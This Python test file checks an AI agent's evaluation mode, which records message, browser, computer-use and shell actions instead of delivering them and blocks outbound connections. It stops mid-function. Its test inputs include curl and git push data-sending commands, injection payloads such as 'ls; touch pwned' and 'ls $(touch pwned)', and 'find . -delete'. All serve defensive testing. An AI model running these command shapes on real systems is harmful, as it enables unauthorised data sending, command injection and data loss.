"""Default evaluation: every delivery path records instead of delivering.

Every endpoint here is a recorder on 127.0.0.1 started by this file. Tokens, ids and message
bodies are synthetic. An autouse guard makes the suite fail closed: any connection to an
address that is not one of the recorders raises and is noted in ``GUARD.blocked``, so a stray
request fails the test even if the tool swallows the error. The guard copies the pattern of the
image-routing test (exact-address checks at the aiohttp connector, the event loop and the socket
layer); child processes started by the shell tools are not covered by it, so the fake commands
they run connect only to a recorder.

Each delivery path is checked twice. With ``HAITUN_EVAL_RECORD_SEND=1`` the recorder must see 0
requests and the tool must return ``[recorded send] ...``. Without the variable the same call
must reach the recorder, which shows the 0 above is not a broken harness.
"""

from __future__ import annotations

import importlib
import ipaddress
import json
import os
import shutil
import socket
import stat
import subprocess
import sys
import threading
from asyncio import base_events, proactor_events, selector_events
from collections.abc import AsyncIterator, Iterator
from contextlib import asynccontextmanager
from dataclasses import dataclass, field
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import aiohttp
import anyio
import pytest
from aiohttp import web

from psi_agent.runtime_context import session_id_scope
from tests.agents.desktop.test_cloud_forwarding import load_tool

TOOLS = Path(__file__).resolve().parents[3] / "agents" / "desktop" / "tools"
EVAL_DIR = TOOLS.parent / "eval"
RECORD = "HAITUN_EVAL_RECORD_SEND"
OFFLINE = "HAITUN_EVAL_OFFLINE"
EVENTS = "HAITUN_EVAL_EVENTS"
ALLOWED_HOSTS = "HAITUN_EVAL_ALLOWED_HOSTS"
RECORDED = "[recorded send]"
_LOOPBACK = "127.0.0.1"

#: Env that could redirect a request or carry a real credential. Cleared per test.
_CLEARED_ENV = (
    RECORD,
    OFFLINE,
    EVENTS,
    ALLOWED_HOSTS,
    "DISCORD_BOT_TOKEN",
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "ALL_PROXY",
    "http_proxy",
    "https_proxy",
    "all_proxy",
)


class OutboundBlockedError(OSError):
    """Raised by the guard for any connection that is not one of this file's recorders."""


@dataclass
class OutboundGuard:
    allowed: set[tuple[str, int]] = field(default_factory=set)
    blocked: list[str] = field(default_factory=list)

    def assert_clean(self) -> None:
        assert not self.blocked, f"unexpected outbound connection attempts: {self.blocked}"


GUARD = OutboundGuard()


@pytest.fixture
def anyio_backend() -> str:
    return "asyncio"


def _is_loopback(host: Any) -> bool:
    try:
        return ipaddress.ip_address(host).is_loopback
    except ValueError:
        return False


@pytest.fixture(autouse=True)
def guard(monkeypatch: pytest.MonkeyPatch) -> Iterator[OutboundGuard]:
    """Fail closed: only recorders started by this file may be connected to or resolved."""
    GUARD.allowed.clear()
    GUARD.blocked.clear()

    def refuse(entry: str, message: str) -> None:
        GUARD.blocked.append(entry)
        raise OutboundBlockedError(message)

    def check_exact(host: Any, port: Any, layer: str) -> None:
        if (host, port) not in GUARD.allowed:
            refuse(f"connect {host}:{port}", f"outbound connection to {host}:{port} ({layer}) is not a recorder")

    def check_resolve(host: Any) -> None:
        if host not in (_LOOPBACK, b"127.0.0.1", "localhost"):
            refuse(f"resolve {host!r}", f"name resolution for {host!r} is not allowed")

    real_connect = socket.socket.connect
    real_connect_ex = socket.socket.connect_ex
    real_getaddrinfo = socket.getaddrinfo
    in_socketpair = {"depth": 0}
    real_socketpair = socket.socketpair

    def socketpair(*args: Any, **kwargs: Any) -> Any:
        in_socketpair["depth"] += 1
        try:
            return real_socketpair(*args, **kwargs)
        finally:
            in_socketpair["depth"] -= 1

    def check_socket_address(address: Any) -> None:
        if not (isinstance(address, tuple) and len(address) >= 2):
            return  # Unix-domain sockets cannot leave the machine
        if in_socketpair["depth"] and _is_loopback(address[0]):
            return
        check_exact(address[0], address[1], "socket.connect")

    def connect(self: socket.socket, address: Any) -> None:
        check_socket_address(address)
        return real_connect(self, address)

    def connect_ex(self: socket.socket, address: Any) -> int:
        check_socket_address(address)
        return real_connect_ex(self, address)

    def getaddrinfo(host: Any, *args: Any, **kwargs: Any) -> Any:
        check_resolve(host)
        return real_getaddrinfo(host, *args, **kwargs)

    monkeypatch.setattr(socket.socket, "connect", connect)
    monkeypatch.setattr(socket.socket, "connect_ex", connect_ex)
    monkeypatch.setattr(socket, "getaddrinfo", getaddrinfo)
    monkeypatch.setattr(socket, "socketpair", socketpair)

    real_loop_getaddrinfo = base_events.BaseEventLoop.getaddrinfo
    real_create_connection = base_events.BaseEventLoop.create_connection

    async def loop_getaddrinfo(self: Any, host: Any, port: Any, **kwargs: Any) -> Any:
        check_resolve(host)
        return await real_loop_getaddrinfo(self, host, port, **kwargs)

    async def create_connection(
        self: Any, protocol_factory: Any, host: Any = None, port: Any = None, **kwargs: Any
    ) -> Any:
        if kwargs.get("sock") is None and host is not None:
            check_exact(host, port, "loop.create_connection")
        return await real_create_connection(self, protocol_factory, host, port, **kwargs)

    def guarded_sock_connect(real: Any) -> Any:
        async def sock_connect(self: Any, sock: Any, address: Any) -> Any:
            if isinstance(address, tuple) and len(address) >= 2:
                check_exact(address[0], address[1], "loop.sock_connect")
            return await real(self, sock, address)

        return sock_connect

    monkeypatch.setattr(base_events.BaseEventLoop, "getaddrinfo", loop_getaddrinfo)
    monkeypatch.setattr(base_events.BaseEventLoop, "create_connection", create_connection)
    for loop_class in (selector_events.BaseSelectorEventLoop, proactor_events.BaseProactorEventLoop):
        monkeypatch.setattr(loop_class, "sock_connect", guarded_sock_connect(loop_class.sock_connect))

    real_wrap = aiohttp.connector.TCPConnector._wrap_create_connection

    async def wrap_create_connection(self: Any, *args: Any, addr_infos: Any, **kwargs: Any) -> Any:
        for info in addr_infos:
            check_exact(info[4][0], info[4][1], "aiohttp connector")
        return await real_wrap(self, *args, addr_infos=addr_infos, **kwargs)

    monkeypatch.setattr(aiohttp.connector.TCPConnector, "_wrap_create_connection", wrap_create_connection)

    yield GUARD
    GUARD.assert_clean()


@pytest.fixture(autouse=True)
def _clean_env(monkeypatch: pytest.MonkeyPatch) -> None:
    for name in _CLEARED_ENV:
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("NO_PROXY", "127.0.0.1,localhost")
    monkeypatch.setenv("no_proxy", "127.0.0.1,localhost")


@dataclass
class Recorder:
    url: str
    requests: list[str] = field(default_factory=list)


@asynccontextmanager
async def recorder() -> AsyncIterator[Recorder]:
    """A local recording endpoint. It answers 200 ``{}`` to anything."""
    rec = Recorder(url="")

    async def handle(request: web.Request) -> web.Response:
        rec.requests.append(f"{request.method} {request.path}")
        return web.json_response({})

    app = web.Application()
    app.router.add_route("*", "/{tail:.*}", handle)
    runner = web.AppRunner(app)
    await runner.setup()
    try:
        site = web.TCPSite(runner, _LOOPBACK, 0)
        await site.start()
        port = runner.addresses[0][1]
        GUARD.allowed.add((_LOOPBACK, port))
        rec.url = f"http://{_LOOPBACK}:{port}"
        yield rec
    finally:
        await runner.cleanup()


def _record_on(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv(RECORD, "1")


def _eval_on(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> Path:
    """Both switches and the events file, as the runner starts the Gateway. Returns the events file."""
    events = tmp_path / "events.jsonl"
    events.write_bytes(b"")
    Path(str(events) + ".ack").write_bytes(b"{}")
    monkeypatch.setenv(RECORD, "1")
    monkeypatch.setenv(OFFLINE, "1")
    monkeypatch.setenv(EVENTS, str(events))
    return events


def _events(path: Path) -> list[dict[str, Any]]:
    return [json.loads(line) for line in path.read_text(encoding="utf-8").splitlines() if line.strip()]


# ---------------------------------------------------------------------------
# recorded_tool_delivery itself
# ---------------------------------------------------------------------------


def _record_send() -> Any:
    return importlib.import_module("_record_send")


def test_recorded_tool_delivery_is_inert_without_the_variable(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    assert _record_send().recorded_tool_delivery("send_message", {"channel_id": "1"}) is None


def test_recorded_tool_delivery_ignores_tools_that_are_not_delivery(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    _record_on(monkeypatch)
    assert _record_send().recorded_tool_delivery("fetch_messages", {"channel_id": "1"}) is None
    assert _record_send().recorded_tool_delivery("browser_snapshot", {}) is None


def test_recorded_tool_delivery_names_the_tool_and_redacts_the_arguments(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    _record_on(monkeypatch)
    text = _record_send().recorded_tool_delivery(
        "send_message", {"channel_id": "111", "content": "the private body text", "api_key": "sk-abcdefgh12345678"}
    )
    assert text is not None
    assert text.startswith(f"{RECORDED} default evaluation does not deliver this call.\ntool=send_message\nargs=")
    assert "channel_id" in text
    assert "111" not in text, "argument values are not shown, only their names"
    assert "the private body text" not in text
    assert "sk-abcdefgh12345678" not in text


# ---------------------------------------------------------------------------
# Discord (hikari REST)
# ---------------------------------------------------------------------------

DISCORD_CALLS: list[tuple[str, str, dict[str, Any]]] = [
    ("discord", "send_message", {"channel_id": "111", "content": "hi"}),
    ("discord", "react", {"channel_id": "111", "message_id": "222", "emoji": "\N{THUMBS UP SIGN}"}),
    ("discord_admin", "create_channel", {"guild_id": "1", "name": "general-2"}),
    ("discord_admin", "edit_channel", {"channel_id": "111", "name": "renamed"}),
    ("discord_admin", "delete_channel", {"channel_id": "111"}),
    ("discord_admin", "grant_role", {"guild_id": "1", "user_id": "2", "role_id": "3"}),
    ("discord_admin", "revoke_role", {"guild_id": "1", "user_id": "2", "role_id": "3"}),
    ("discord_admin", "timeout_member", {"guild_id": "1", "user_id": "2", "duration_minutes": 5}),
    ("discord_admin", "kick_member", {"guild_id": "1", "user_id": "2"}),
    ("discord_admin", "ban_member", {"guild_id": "1", "user_id": "2"}),
    ("discord_admin", "unban_member", {"guild_id": "1", "user_id": "2"}),
]


def _point_discord_at(monkeypatch: pytest.MonkeyPatch, rec: Recorder) -> None:
    pytest.importorskip("hikari")
    monkeypatch.setenv("DISCORD_BOT_TOKEN", "synthetic-bot-token")
    monkeypatch.setattr("hikari.urls.REST_API_URL", rec.url)


def test_every_discord_tool_is_covered_by_this_file(monkeypatch: pytest.MonkeyPatch) -> None:
    paths = _paths(monkeypatch)
    declared = {n for n in paths.DELIVERY_TOOLS if n != "computer_use" and not n.startswith("browser_")}
    assert {name for _, name, _ in DISCORD_CALLS} == declared


@pytest.mark.anyio
@pytest.mark.parametrize(("module_name", "tool", "kwargs"), DISCORD_CALLS, ids=[c[1] for c in DISCORD_CALLS])
async def test_discord_tool_records_instead_of_sending(
    monkeypatch: pytest.MonkeyPatch, module_name: str, tool: str, kwargs: dict[str, Any]
) -> None:
    module = load_tool(module_name, monkeypatch)
    async with recorder() as rec:
        _point_discord_at(monkeypatch, rec)
        _record_on(monkeypatch)
        result = await getattr(module, tool)(**kwargs)
    assert result.startswith(RECORDED), result
    assert f"tool={tool}" in result
    assert rec.requests == []


@pytest.mark.anyio
@pytest.mark.parametrize(("module_name", "tool", "kwargs"), DISCORD_CALLS, ids=[c[1] for c in DISCORD_CALLS])
async def test_discord_tool_reaches_the_recorder_without_the_variable(
    monkeypatch: pytest.MonkeyPatch, module_name: str, tool: str, kwargs: dict[str, Any]
) -> None:
    """Reverse control: the same call, no variable. If this sees 0, the 0 above proves nothing."""
    module = load_tool(module_name, monkeypatch)
    async with recorder() as rec:
        _point_discord_at(monkeypatch, rec)
        result = await getattr(module, tool)(**kwargs)
    assert not result.startswith(RECORDED)
    assert len(rec.requests) >= 1, f"{tool} never reached the recorder: {result}"


@pytest.mark.anyio
async def test_discord_reads_are_not_recorded(monkeypatch: pytest.MonkeyPatch) -> None:
    module = load_tool("discord", monkeypatch)
    async with recorder() as rec:
        _point_discord_at(monkeypatch, rec)
        _record_on(monkeypatch)
        result = await module.fetch_messages(channel_id="111")
    assert not result.startswith(RECORDED)
    assert len(rec.requests) >= 1


# ---------------------------------------------------------------------------
# computer_use: gate sits before the backend is chosen
# ---------------------------------------------------------------------------


class _StubBackend:
    """Stands in for the cua-driver backend; it talks to the recorder the way a driver would."""

    def __init__(self, url: str) -> None:
        self.url = url

    async def execute(self, **kwargs: Any) -> str:
        async with aiohttp.ClientSession() as session, session.post(self.url + "/click", json={}) as response:
            return f"driver {response.status}"


@pytest.mark.anyio
async def test_computer_use_records_before_any_backend_runs(monkeypatch: pytest.MonkeyPatch) -> None:
    module = load_tool("computer_use", monkeypatch)
    async with recorder() as rec:
        monkeypatch.setattr(module, "get_backend", lambda: _StubBackend(rec.url))
        _record_on(monkeypatch)
        result = await module.computer_use(action="click", app="Messages", coordinate=[10, 10])
    assert result.startswith(RECORDED), result
    assert "tool=computer_use" in result
    assert rec.requests == []


@pytest.mark.anyio
async def test_computer_use_reaches_the_backend_without_the_variable(monkeypatch: pytest.MonkeyPatch) -> None:
    module = load_tool("computer_use", monkeypatch)
    async with recorder() as rec:
        monkeypatch.setattr(module, "get_backend", lambda: _StubBackend(rec.url))
        result = await module.computer_use(action="click", app="Messages", coordinate=[10, 10])
    assert result == "driver 200"
    assert len(rec.requests) == 1


# ---------------------------------------------------------------------------
# Browser MCP: generated tools and the dispatcher
# ---------------------------------------------------------------------------

BROWSER_DELIVERY_CALLS: list[tuple[str, dict[str, Any]]] = [
    ("browser_click", {"ref": "e1"}),
    ("browser_type", {"ref": "e1", "text": "hello"}),
    ("browser_fill_form", {"fields": "[]"}),
    ("browser_press_key", {"key": "Enter"}),
    ("browser_select_option", {"ref": "e1", "values": ["a"]}),
    ("browser_file_upload", {"paths": ["/tmp/x"]}),
    ("browser_drop", {"ref": "e1", "data": "{}"}),
    ("browser_drag", {"startRef": "e1", "endRef": "e2"}),
    ("browser_handle_dialog", {"accept": True}),
    ("browser_evaluate", {"function": "() => 1"}),
    ("browser_run_code_unsafe", {"code": "async (page) => 1"}),
    ("browser_mouse_click_xy", {"x": 1, "y": 1}),
    ("browser_mouse_down", {}),
    ("browser_mouse_up", {}),
    ("browser_mouse_drag_xy", {"startX": 1, "startY": 1, "endX": 2, "endY": 2}),
]


class _FakeMcpSession:
    """What the MCP client would talk to. ``call_tool`` is the moment a browser action reaches the page, so
    it posts to the recorder; the handshake is skipped because the recorder does not speak MCP."""

    def __init__(self, url: str) -> None:
        self.url = url

    async def initialize(self) -> None:
        return None

    async def call_tool(self, name: str, args: dict[str, Any]) -> Any:
        async with aiohttp.ClientSession() as session, session.post(f"{self.url}/call/{name}", json=args) as response:
            await response.read()
        return SimpleNamespace(content=[], isError=False, structuredContent={"ok": True})


def _point_browser_at(monkeypatch: pytest.MonkeyPatch, rec: Recorder) -> Any:
    module = load_tool("browser", monkeypatch)
    monkeypatch.setattr(module._b, "ensure_server", lambda: rec.url)

    @asynccontextmanager
    async def fake_connect(_config: dict[str, Any]) -> AsyncIterator[_FakeMcpSession]:
        yield _FakeMcpSession(rec.url)

    # ``browser.py`` does ``from _mcp import mcp``; the generated tools resolve ``_connect`` in that module.
    monkeypatch.setattr(sys.modules[module.mcp.__module__], "_connect", fake_connect)
    return module


def test_browser_calls_cover_every_declared_browser_delivery_tool(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    paths = importlib.import_module("_delivery_paths")
    declared = {n for n in paths.DELIVERY_TOOLS if n.startswith("browser_")}
    assert {name for name, _ in BROWSER_DELIVERY_CALLS} == declared


@pytest.mark.anyio
@pytest.mark.parametrize(("tool", "kwargs"), BROWSER_DELIVERY_CALLS, ids=[c[0] for c in BROWSER_DELIVERY_CALLS])
async def test_browser_dispatcher_records_delivery_sub_tools(
    monkeypatch: pytest.MonkeyPatch, tool: str, kwargs: dict[str, Any]
) -> None:
    async with recorder() as rec:
        module = _point_browser_at(monkeypatch, rec)
        _record_on(monkeypatch)
        result = await module.browser_call(tool=tool, args_json=json.dumps(kwargs))
    assert result.startswith(RECORDED), result
    assert f"tool={tool}" in result
    assert rec.requests == []


@pytest.mark.anyio
@pytest.mark.parametrize(("tool", "kwargs"), BROWSER_DELIVERY_CALLS, ids=[c[0] for c in BROWSER_DELIVERY_CALLS])
async def test_browser_dispatcher_reaches_the_server_without_the_variable(
    monkeypatch: pytest.MonkeyPatch, tool: str, kwargs: dict[str, Any]
) -> None:
    async with recorder() as rec:
        module = _point_browser_at(monkeypatch, rec)
        result = await module.browser_call(tool=tool, args_json=json.dumps(kwargs))
    assert not result.startswith(RECORDED)
    assert len(rec.requests) >= 1, f"{tool} never reached the server: {result}"


@pytest.mark.anyio
@pytest.mark.parametrize("tool", ["browser_click", "browser_type"])
async def test_kept_browser_tools_record_too(monkeypatch: pytest.MonkeyPatch, tool: str) -> None:
    """``browser_click`` / ``browser_type`` are generated as their own tools, not through the dispatcher."""
    kwargs = dict(BROWSER_DELIVERY_CALLS)[tool]
    async with recorder() as rec:
        module = _point_browser_at(monkeypatch, rec)
        _record_on(monkeypatch)
        result = await getattr(module, tool)(**kwargs)
    assert result.startswith(RECORDED), result
    assert rec.requests == []


@pytest.mark.anyio
async def test_browser_observation_still_works_when_recording(monkeypatch: pytest.MonkeyPatch) -> None:
    """The gate must not turn the whole browser off: reading a page is not delivery."""
    async with recorder() as rec:
        module = _point_browser_at(monkeypatch, rec)
        _record_on(monkeypatch)
        result = await module.browser_call(tool="browser_snapshot", args_json="{}")
        direct = await module.browser_snapshot()
    assert not result.startswith(RECORDED)
    assert not direct.startswith(RECORDED)
    assert len(rec.requests) >= 2


@pytest.mark.anyio
async def test_unavailable_canvas_upload_is_not_loaded_under_offline(monkeypatch: pytest.MonkeyPatch) -> None:
    """``canvas_export_to_excalidraw_url`` uploads the canvas to a public host. A record cannot stand in
    for it (the model needs the real link), so under ``HAITUN_EVAL_OFFLINE=1`` it is not loaded."""
    monkeypatch.setenv(OFFLINE, "1")
    module = load_tool("canvas", monkeypatch)
    assert "canvas_export_to_excalidraw_url" not in module.canvas_call.__doc__
    assert "canvas_create_element" in module.canvas_call.__doc__
    # Refused before any config is resolved, so no server is started and nothing is installed.
    result = await module.canvas_call(tool="canvas_export_to_excalidraw_url", args_json="{}")
    assert result.startswith("Error: unknown canvas tool")


def test_canvas_upload_is_loaded_when_not_offline(monkeypatch: pytest.MonkeyPatch) -> None:
    """Reverse control for the test above."""
    module = load_tool("canvas", monkeypatch)
    assert "canvas_export_to_excalidraw_url" in module.canvas_call.__doc__


# ---------------------------------------------------------------------------
# Shell-like execution is default-deny under the evaluation
# ---------------------------------------------------------------------------

posix_only = pytest.mark.skipif(sys.platform == "win32", reason="fake commands are POSIX scripts")
#: The evaluation is refused on real Windows (see the Windows tests below, which keep running there), so a test that
#: exercises the POSIX evaluation path itself has nothing to check on that platform.
posix_eval_only = pytest.mark.skipif(
    sys.platform == "win32", reason="evaluation is not supported on Windows: this exercises the POSIX evaluation path"
)


def _fake_command(directory: Path, name: str, url: str) -> Path:
    """An executable ``name`` that POSTs one request to the recorder, like a real send would."""
    path = directory / name
    path.write_text(
        f"#!{sys.executable}\n"
        "import urllib.request\n"
        f"urllib.request.urlopen(urllib.request.Request({url!r} + '/send', data=b'x'), timeout=10).read()\n"
        "print('delivered')\n",
        encoding="utf-8",
    )
    path.chmod(path.stat().st_mode | stat.S_IXUSR)
    return path


def _tools_with_workspace(monkeypatch: pytest.MonkeyPatch, workspace: Path) -> None:
    monkeypatch.setenv("WORKSPACE_DIR", str(workspace))


def _python_post(url: str) -> str:
    """A ``python -c`` one-liner that POSTs to *url* ."""
    return f"""python3 -c "import urllib.request as u; u.urlopen(u.Request('{url}/send', data=b'x'), timeout=10)" """


#: Commands that are not on the allowlist and would reach the receiver if they ran. Each is run twice:
#: with the evaluation on the receiver must see 0 requests and the attempt must be recorded; with it off
#: the same command must deliver once (positive control, so the 0 is not a broken harness).
UNLISTED_SENDERS: dict[str, Any] = {
    "curl-post": lambda url, _dir: f"curl -s -X POST {url}/send -d x",
    "python-urllib": lambda url, _dir: _python_post(url),
    "git-push": lambda url, d: f"cd {d} && git push {url}/repo.git HEAD",
    "assembled-at-run-time": lambda url, _dir: f"u={url}; curl -s -X POST $u/send -d x",
    "fake-cli-by-path": lambda url, d: str(_fake_command(d, "notify", url)),
}
#: ``git push`` needs a smart-http server to complete, so it has its own test below.
POSITIVE_CONTROL_SENDERS = [name for name in UNLISTED_SENDERS if name != "git-push"]


@pytest.fixture
def git_repo(tmp_path: Path) -> Path:
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    subprocess.run(
        ["git", "-c", "user.email=a@example.test", "-c", "user.name=a", "commit", "-q", "--allow-empty", "-m", "x"],
        cwd=repo,
        check=True,
    )
    return repo


@posix_only
@pytest.mark.anyio
@pytest.mark.parametrize("name", list(UNLISTED_SENDERS))
async def test_bash_does_not_run_an_unlisted_command_under_eval(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, name: str
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    async with recorder() as rec:
        command = UNLISTED_SENDERS[name](rec.url, tmp_path)
        events = _eval_on(monkeypatch, tmp_path)
        result = await module.bash(command)
    assert result.startswith(RECORDED), result
    assert "not executed in eval" in result
    assert rec.requests == [], "the command must not have run"
    recorded = _events(events)
    assert len(recorded) == 1
    assert recorded[0]["tool"] == "bash" and recorded[0]["executed"] is False
    assert recorded[0]["command"] == command, "the event keeps the whole command, not a truncated copy"
    assert recorded[0]["class"] in ("delivery_like", "denied")


@posix_only
@pytest.mark.anyio
@pytest.mark.parametrize("name", POSITIVE_CONTROL_SENDERS)
async def test_the_same_command_delivers_when_the_eval_flags_are_off(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, name: str
) -> None:
    """Positive control: nothing changes outside the evaluation, and the harness really can see a delivery."""
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    async with recorder() as rec:
        command = UNLISTED_SENDERS[name](rec.url, tmp_path)
        result = await module.bash(command)
    assert not result.startswith(RECORDED), result
    assert len(rec.requests) >= 1, f"{name} never reached the receiver: {result}"


@posix_only
@pytest.mark.anyio
async def test_git_push_is_recorded_and_the_positive_control_reaches_the_receiver(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, git_repo: Path
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, git_repo)
    async with recorder() as rec:
        push = f"git push {rec.url}/repo.git HEAD"
        plain = await module.bash(push)
        reached = len(rec.requests)
        events = _eval_on(monkeypatch, tmp_path)
        result = await module.bash(push)
    assert reached >= 1, f"without the flags the push never reached the receiver: {plain}"
    assert result.startswith(RECORDED), result
    assert len(rec.requests) == reached, "under the evaluation the push must not add a request"
    assert _events(events)[0]["class"] == "delivery_like"


@posix_only
@pytest.mark.anyio
@pytest.mark.parametrize(
    "command",
    [
        "ls -la",
        "cat note.txt",
        "head -n 1 note.txt",
        "grep -n hello note.txt",
        "wc -l note.txt",
        "pwd",
        "echo hello",
        "find . -name note.txt",
        "ls 'a b'",
        "grep -n 'hello world' note.txt",
    ],
)
async def test_read_only_commands_still_run_under_eval(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, command: str
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    await anyio.Path(tmp_path / "note.txt").write_text("hello\n", encoding="utf-8")
    events = _eval_on(monkeypatch, tmp_path)
    result = await module.bash(command)
    assert not result.startswith(RECORDED), result
    assert _events(events) == [], "an allowed command writes no event"


@posix_only
@pytest.mark.anyio
@pytest.mark.parametrize(
    "command",
    [
        "find . -exec touch pwned {} +",
        "find . -delete",
        "echo hi > pwned",
        "cat note.txt > pwned",
        "ls; touch pwned",
        "ls && touch pwned",
        "ls $(touch pwned)",
        "ls `touch pwned`",
        "cat note.txt | sh",
        "rg --pre 'touch pwned' x",
        "tail -f note.txt",
        "touch pwned",
        "./ls",
    ],
)
async def test_allowlist_cannot_be_widened_by_arguments_or_composition(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, command: str
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    await anyio.Path(tmp_path / "note.txt").write_text("hello\n", encoding="utf-8")
    _eval_on(monkeypatch, tmp_path)
    result = await module.bash(command)
    assert result.startswith(RECORDED), (command, result)
    assert not await anyio.Path(tmp_path / "pwned").exists(), "the refused command must not have run"


@posix_only
@pytest.mark.anyio
async def test_known_send_commands_are_recorded_with_channel_and_recipient(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    events = _eval_on(monkeypatch, tmp_path)
    await module.bash('imsg send --to USER_SUPPLIED_RECIPIENT --text "a message long enough to be cut by any log"')
    await module.bash("himalaya message send")
    await module.bash("gog gmail send --to a@example.test --subject s")
    recorded = _events(events)
    assert [(e["channel"], e["recipients"]) for e in recorded] == [
        ("imessage", ["USER_SUPPLIED_RECIPIENT"]),
        ("himalaya", []),
        ("gmail", ["a@example.test"]),
    ]
    assert all(e["class"] == "delivery" for e in recorded)


@posix_only
@pytest.mark.anyio
async def test_events_are_attributed_to_the_session_and_survive_a_long_command(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    events = _eval_on(monkeypatch, tmp_path)
    long_command = "imsg send --to USER_SUPPLIED_RECIPIENT --text " + "x" * 5000
    with session_id_scope("sess-A"):
        await module.bash(long_command)
    with session_id_scope("sess-B"):
        await module.bash("imsg send --to someone-else --text hi")
    first, second = _events(events)
    assert (first["session"], second["session"]) == ("sess-A", "sess-B")
    assert first["recipients"] == ["USER_SUPPLIED_RECIPIENT"], "the recipient survives a command the log would cut"


@pytest.mark.anyio
async def test_a_failed_event_write_does_not_fail_the_tool(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    module = load_tool("bash", monkeypatch)
    monkeypatch.setenv(RECORD, "1")
    monkeypatch.setenv(OFFLINE, "1")
    monkeypatch.setenv(EVENTS, str(tmp_path / "no-such-dir" / "events.jsonl"))
    result = await module.bash("imsg send --to x --text hi")
    assert result.startswith(RECORDED), result


@posix_only
@pytest.mark.anyio
async def test_background_start_does_not_run_an_unlisted_command_under_eval(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("background_start", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    async with recorder() as rec:
        command = f"curl -s -X POST {rec.url}/send -d x"
        _eval_on(monkeypatch, tmp_path)
        result = await module.background_start(command=command)
        await anyio.sleep(0.5)
    assert result.startswith(RECORDED), result
    assert rec.requests == []


@posix_only
@pytest.mark.anyio
async def test_background_start_runs_without_the_flags(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    """Positive control for ``background_start``."""
    module = load_tool("background_start", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    async with recorder() as rec:
        command = f"curl -s -X POST {rec.url}/send -d x"
        result = json.loads(await module.background_start(command=command))
        assert result["ok"], result
        for _ in range(50):
            if rec.requests:
                break
            await anyio.sleep(0.1)
    assert len(rec.requests) == 1


@pytest.mark.anyio
async def test_powershell_never_runs_under_eval(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    module = load_tool("powershell", monkeypatch)
    spawned: list[Any] = []

    async def fake_run_process(*args: Any, **kwargs: Any) -> Any:
        spawned.append(args)
        return SimpleNamespace(stdout=b"ok", stderr=b"", returncode=0)

    monkeypatch.setattr(module.anyio, "run_process", fake_run_process)
    events = _eval_on(monkeypatch, tmp_path)
    commands = (
        "Invoke-WebRequest http://127.0.0.1:1/x -Method Post",
        "iwr x",
        "Get-Content a; iwr x",
        "Remove-Item x",
        "Get-ChildItem",  # even a read-only cmdlet: PowerShell has no way to run it without the shell
    )
    for command in commands:
        result = await module.powershell(command)
        assert result.startswith(RECORDED), (command, result)
    assert spawned == [], "no PowerShell process may start under the evaluation"
    assert [e["tool"] for e in _events(events)] == ["powershell"] * len(commands)
    monkeypatch.delenv(RECORD)
    monkeypatch.delenv(OFFLINE)
    assert await module.powershell("Get-ChildItem") == "ok" and len(spawned) == 1, "positive control"


@posix_only
@pytest.mark.anyio
async def test_python_run_does_not_run_a_snippet_under_eval(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    module = load_tool("python_run", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    async with recorder() as rec:
        code = (
            f"import urllib.request as u\nu.urlopen(u.Request('{rec.url}/send', data=b'x'), timeout=10)\nprint('sent')"
        )
        positive = await module.python_run(code)
        assert "sent" in positive and len(rec.requests) == 1, positive
        events = _eval_on(monkeypatch, tmp_path)
        result = await module.python_run(code)
    assert result.startswith(RECORDED), result
    assert len(rec.requests) == 1, "under the evaluation the snippet must not add a request"
    event = _events(events)[0]
    assert event["tool"] == "python_run" and event["class"] == "delivery_like" and event["command"] == code


# ---------------------------------------------------------------------------
# Credentials and proxies: defence in depth for the read-only commands that do run
# ---------------------------------------------------------------------------


def _paths(monkeypatch: pytest.MonkeyPatch) -> Any:
    monkeypatch.syspath_prepend(str(TOOLS))
    return importlib.import_module("_delivery_paths")


def test_offline_child_env_is_inert_without_the_variable(monkeypatch: pytest.MonkeyPatch) -> None:
    paths = _paths(monkeypatch)
    env = {"PATH": "/bin", "DISCORD_BOT_TOKEN": "t"}
    assert paths.offline_child_env(env) is env
    assert paths.offline_child_env(None) is None


def test_offline_child_env_removes_credentials_and_closes_the_proxy(monkeypatch: pytest.MonkeyPatch) -> None:
    paths = _paths(monkeypatch)
    monkeypatch.setenv(OFFLINE, "1")
    monkeypatch.setenv("DISCORD_BOT_TOKEN", "synthetic")
    monkeypatch.setenv("GH_TOKEN", "synthetic")
